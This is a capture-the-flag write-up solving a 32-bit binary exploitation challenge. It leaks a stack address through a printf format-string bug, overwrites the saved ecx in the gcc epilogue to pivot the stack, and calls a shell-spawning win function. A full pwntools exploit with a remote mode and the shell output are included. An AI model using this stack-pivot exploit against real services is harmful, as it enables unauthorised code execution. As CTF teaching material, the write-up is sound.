---
title: oldschool
date: 2026-11-28
category: pwn
event: RE:UN10N CTF 2025
standfirst: >-
  No canary, no PIE, and a format string leak. The interesting part is not the
  overflow, it is the epilogue that restores esp from ecx.
summary: RE:UN10N CTF 2025 · stack pivot through ecx, no canary to stop us
flags: 1 of 1
---

A 32-bit binary with two `gets` calls and two `printf(input)` calls. The obvious
paths are a plain ret2win and a format string write, but the ret2win does not work
as-is: there is a stack realignment in the epilogue that you have to cooperate with.
Once you see it, the whole challenge is six lines.

<div class="table-wrap">
<table class="data">
  <caption>checksec ./main</caption>
  <thead>
    <tr><th>property</th><th>value</th></tr>
  </thead>
  <tbody>
    <tr><td>arch</td><td data-v="info">i386-32-little</td></tr>
    <tr><td>RELRO</td><td data-v="partial">Partial</td></tr>
    <tr><td>canary</td><td data-v="bad">none</td></tr>
    <tr><td>NX</td><td data-v="good">enabled</td></tr>
    <tr><td>PIE</td><td data-v="bad">no (base 0x8048000)</td></tr>
    <tr><td>stripped</td><td data-v="bad">no</td></tr>
  </tbody>
</table>
</div>

NX rules out shellcode on the stack. No PIE means `win` is a fixed address, and no
canary means the return path is reachable from a buffer overflow. So the target is
`win` and the only question is how to get there.

## The target

`win` spawns a shell if its argument matches a hardcoded string:

<div class="code">
  <div class="code-cap">main.c — the function we want</div>
<pre><code><span class="k">void</span> <span class="n">win</span>(<span class="k">char</span> *password)
{
    <span class="k">if</span> (strcmp(password, <span class="s">"hwhwhwhwhwhw"</span>) == <span class="n">0</span>)
    {
        system(<span class="s">"/bin/sh"</span>);
    }
}</code></pre>
</div>

Nothing clever there. The string lives in `.rodata`, and since the binary is not
PIE, its address is fixed too — grab it once with `next(elf.search(b'hwhwhwhwhwhw'))`
and hardcode the result.

## The two bugs

<div class="code">
  <div class="code-cap">main.c — the interesting part</div>
<pre><code>    <span class="k">char</span> input[<span class="n">15</span>];
    <span class="k">char</span> password[<span class="n">15</span>];
<!-- -->
    printf(<span class="s">"simple pwn... no trickery needed...\n"</span>);
    gets(input);        <span class="c">// overflow</span>
    printf(input);      <span class="c">// format string</span>
    printf(<span class="s">"\nsay yer magic words: "</span>);
    gets(password);     <span class="c">// overflow</span>
    printf(password);   <span class="c">// format string</span>
<!-- -->
    <span class="k">if</span> ((strcmp(input, <span class="s">"hehehehehehehe"</span>) == <span class="n">0</span>) &amp;&amp; ...)</code></pre>
</div>

Four bugs, two of each kind. `gets` gives the overflow, `printf(input)` gives the
read. The `strcmp` gate at the end is irrelevant: we never intend to reach it.

## The epilogue that changes the plan

The natural payload is `padding + &win + ret + &"hwhwhwhwhwhw"`. That does not work
here, and the reason is visible in the disassembly:

<div class="code">
  <div class="code-cap">main+0x119 — epilogue</div>
<pre><code>  <span class="n">8049312</span>: lea    esp, [ebp-<span class="n">0x8</span>]
  <span class="n">8049315</span>: pop    ecx
  <span class="n">8049316</span>: pop    ebx
  <span class="n">8049317</span>: pop    ebp
  <span class="n">8049318</span>: lea    esp, [ecx-<span class="n">0x4</span>]   <span class="c">// esp comes from ecx, not ebp</span>
  <span class="n">804931b</span>: ret</code></pre>
</div>

`esp` is rebuilt from `ecx` — the classic gcc 32-bit realignment dance. The saved
`ecx` sits at `[ebp-8]`, which is *inside* the overflowable frame, so we control it.
That turns a normal overflow into a controlled stack pivot: whatever we put at
`[ebp-8]` decides where `esp` points when `ret` runs.

## Leaking a stack address

The pivot needs an absolute stack address, so we need a leak. The first
`printf(input)` is a format string bug; walk the varargs with `%N$p` until something
looks like a stack pointer:

<div class="code">
  <div class="code-cap">fuzz.py</div>
<pre><code><span class="k">from</span> pwn <span class="k">import</span> *
<!-- -->
elf = context.binary = ELF(<span class="s">'./main'</span>, checksec=<span class="k">False</span>)
<!-- -->
<span class="k">for</span> i <span class="k">in</span> range(<span class="n">20</span>):
    <span class="k">try</span>:
        io = process(level=<span class="s">'error'</span>)
        io.sendlineafter(<span class="s">b'needed...\n'</span>, <span class="s">f'%{i}$p'</span>.encode())
        result = io.recvline().decode()
        <span class="k">if</span> result:
            print(<span class="s">f"{i}: {result.strip()}"</span>)
    <span class="k">except</span> EOFError:
        <span class="k">pass</span></code></pre>
</div>

Index 12 lands on the stack:

<div class="code">
  <div class="code-cap">output</div>
<pre><code><span class="c">...</span>
<span class="n">10</span>: 0xf7fc1400
<span class="n">11</span>: (nil)
<span class="n">12</span>: 0xffffd3a0     <span class="c">&lt;-- stack</span>
<span class="n">13</span>: 0xf7faae34
<span class="c">...</span></code></pre>
</div>

`%12$p` is stable across runs. The distance from that leak to the slot we want in
`ecx` was measured in gdb: **48 bytes below the leak**. That constant is the only
magic number in the challenge. Measured layout:

<div class="code">
  <div class="code-cap">gdb — password buffer vs. saved registers</div>
<pre><code>P(ebp-<span class="n">0x26</span>) = <span class="n">0xffffd9a2</span>   <span class="c">// buffer start</span>
ebp-<span class="n">0x8</span>       = <span class="n">0xffffd9c0</span>   <span class="c">// = buffer+30, the ecx slot</span>
leak        = <span class="n">0xffffd9e0</span>
leak - <span class="n">48</span>   = <span class="n">0xffffd9b0</span>   <span class="c">// = buffer+14, i.e. 4 past &amp;win</span></code></pre>
</div>

So `stack` is not the buffer start — it is the address of `&win` plus four. The
epilogue's `lea esp, [ecx-4]` is what turns it back into the address of `&win`.

## Building the payload

The payload goes into `gets(password)`, whose buffer starts at `[ebp-0x26]`. The
three saved registers we care about sit at `[ebp-0x8]`, `[ebp-0x4]`, `[ebp]` — so
the first 10 bytes of padding, then `&win`, then the argument, then the tail that
overwrites `ecx`/`ebx`/`ebp`:

<div class="table-wrap">
<table class="data">
  <caption>payload layout (password buffer)</caption>
  <thead>
    <tr><th>offset</th><th>bytes</th><th>value</th></tr>
  </thead>
  <tbody>
    <tr><td>+0</td><td>10</td><td><code>A</code> × 10 — fill up to &amp;win</td></tr>
    <tr><td>+10</td><td>4</td><td><code>&amp;win</code> — the pivoted EIP</td></tr>
    <tr><td>+14</td><td>4</td><td><code>0</code> — win's return address</td></tr>
    <tr><td>+18</td><td>4</td><td><code>&amp;"hwhwhwhwhwhw"</code> — win's argument</td></tr>
    <tr><td>+22</td><td>4</td><td>padding</td></tr>
    <tr><td>+26</td><td>4</td><td>padding</td></tr>
    <tr><td>+30</td><td>4</td><td><code>stack</code> — becomes ecx</td></tr>
  </tbody>
</table>
</div>

`ecx` gets set to `buffer+14` — four bytes past `&win` — and the epilogue does
`lea esp, [ecx-0x4]`, which lands `esp` exactly on `&win`. Then `ret` pops it, `win`
runs, and its argument is read from `[esp+8]`, which is the `.rodata` pointer we put
at +18. Offset +22 is filler: `gets` only needs to reach `ebp-8`, not `ebp+4`.

<div class="note">
  <b>WHY &amp;WIN SITS AT +10</b>
  The 10 bytes of `A` are not decorative padding: they are the distance from the
  buffer start to where `&win` must live, and `ecx` (at +30) is 20 bytes past that.
  One dword of slop and you crash inside <code>strcmp</code> instead of getting a
  shell.
</div>

## Exploit

The full script, same as `exploit.py`, including the `start()` helper so it runs
locally, under gdb, or against the remote with `REMOTE=1`:

<div class="code">
  <div class="code-cap">exploit.py</div>
<pre><code><span class="k">from</span> pwn <span class="k">import</span> *
<!-- -->
<span class="k">def</span> <span class="n">start</span>(argv=[], *a, **kw):
    <span class="k">if</span> args.GDB:
        <span class="k">return</span> gdb.debug([exe] + argv, gdbscript=gdbscript, *a, **kw)
    <span class="k">elif</span> args.REMOTE:
        <span class="k">return</span> remote(sys.argv[<span class="n">1</span>], sys.argv[<span class="n">2</span>], *a, **kw)
    <span class="k">else</span>:
        <span class="k">return</span> process([exe] + argv, *a, **kw)
<!-- -->
gdbscript = <span class="s">'''
init-pwndbg
set follow-fork-mode parent
set follow-exec-mode same
b *0x0804925d
b *0x080492b1
b *0x080492cc
continue
'''</span>.format(**locals())
<!-- -->
exe = <span class="s">'./main'</span>
elf = context.binary = ELF(exe, checksec=<span class="k">False</span>)
context.terminal = [<span class="s">'tmux'</span>, <span class="s">'splitw'</span>, <span class="s">'-h'</span>]
context.log_level = <span class="s">'debug'</span>
<!-- -->
<span class="k">def</span> <span class="n">logleak</span>(name, val):  log.success(name+<span class="s">' = %#x'</span> % val)
<span class="k">def</span> <span class="n">loglibc</span>(): log.success(<span class="s">'libc addr = %#x'</span> % libc.address)
<span class="k">def</span> <span class="n">logbase</span>(): log.success(<span class="s">'pie addr = %#x'</span> % elf.address)
<span class="k">def</span> <span class="n">sa</span>(delim,data): <span class="k">return</span> io.sendafter(delim,data)
<span class="k">def</span> <span class="n">sla</span>(delim,line): <span class="k">return</span> io.sendlineafter(delim,line)
<span class="k">def</span> <span class="n">sl</span>(line): <span class="k">return</span> io.sendline(line)
<!-- -->
<!-- -->
<span class="c"># ===========================================================</span>
<span class="c">#                    EXPLOIT GOES HERE</span>
<span class="c"># ===========================================================</span>
<!-- -->
<span class="c"># Lib-C library, can use pwninit/patchelf to patch binary</span>
<span class="c"># libc = ELF("./libc.so.6")</span>
<span class="c"># ld = ELF("./ld-2.27.so")</span>
<!-- -->
<!-- -->
io = start()
<!-- -->
win = elf.sym[<span class="s">"win"</span>]
str = next(elf.search(<span class="s">b'hwhwhwhwhwhw'</span>))
<!-- -->
sla(<span class="s">b'...\n'</span>,<span class="s">b'%12$p'</span>)
leak = int(io.recvline().strip(),<span class="n">16</span>)
stack = leak - <span class="n">48</span>
<!-- -->
logleak(<span class="s">'stack leak'</span>,leak)
logleak(<span class="s">'payload address'</span>,stack)
logleak(<span class="s">'win'</span>,win)
<!-- -->
payload = flat([
    <span class="s">b'A'</span>*<span class="n">10</span>,
    p32(win),
    p32(<span class="n">0</span>),
    p32(str),
    p32(stack)*<span class="n">3</span>,
])
<!-- -->
sl(payload)
<!-- -->
io.interactive()</code></pre>
</div>

The three breakpoints in `gdbscript` are the three `gets`/`printf` calls in `main`.
With `GDB=1` the script drops you at the first one with the context already loaded;
with `REMOTE=1 ./exploit.py <host> <port>` it goes straight to the service.

Running it against the local binary:

<div class="code">
  <div class="code-cap">$ python3 exploit.py</div>
<pre><code>*<span class="c"> stack leak      = 0xff841250</span>
*<span class="c"> payload address = 0xff841220</span>
*<span class="c"> win             = 0x80491b6</span>
AAAAAAAAAA<span class="c">...</span>expected tbh...
$ id
uid=1000(user) gid=1000(user) groups=1000(user)</code></pre>
</div>

The shell arrives before the `expected tbh...` line prints, which is a nice tell
that the pivot happened: `main` never reached its own `strcmp` gate.
